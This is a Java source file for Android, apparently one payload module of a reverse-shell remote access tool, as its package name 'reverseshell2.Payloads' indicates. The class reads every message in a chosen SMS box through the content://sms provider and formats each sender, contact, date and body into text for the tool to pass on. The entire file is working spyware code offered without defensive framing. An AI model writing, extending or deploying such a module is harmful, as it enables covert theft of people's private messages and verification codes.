package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

import java.util.Date;

public class readSMS {
    private final Context context;

    public readSMS(Context context) {
        this.context = context;
    }

    public String readSMSBox(String box) {
        Uri SMSURI = Uri.parse("content://sms/" + box);
        StringBuilder sms = new StringBuilder();
        Cursor cur = null;
        try {
            cur = context.getContentResolver().query(SMSURI, null, null, null, null);
            if (cur != null && cur.moveToFirst()) {
                for (int i = 0; i < cur.getCount(); ++i) {
                    String number = cur.getString(cur.getColumnIndexOrThrow("address"));
                    String date = cur.getString(cur.getColumnIndexOrThrow("date"));
                    String person = cur.getString(cur.getColumnIndexOrThrow("person"));
                    Long epoch = Long.parseLong(date);
                    Date fDate = new Date(epoch);
                    String body = cur.getString(cur.getColumnIndexOrThrow("body"));
                    sms.append("#").append(i).append("\n")
                            .append("Number : ").append(number).append("\n")
                            .append("Person : ").append(person).append("\n")
                            .append("Date : ").append(fDate).append("\n")
                            .append("Body : ").append(body).append("\n\n");
                    cur.moveToNext();
                }
                sms.append("\n");
            }
        } catch (SecurityException e) {
            return "Permission denied: " + e.getMessage() + "\n";
        } catch (Exception e) {
            return "Unable to read SMS: " + e.getMessage() + "\n";
        } finally {
            if (cur != null) {
                cur.close();
            }
        }
        return sms.toString();
    }
}
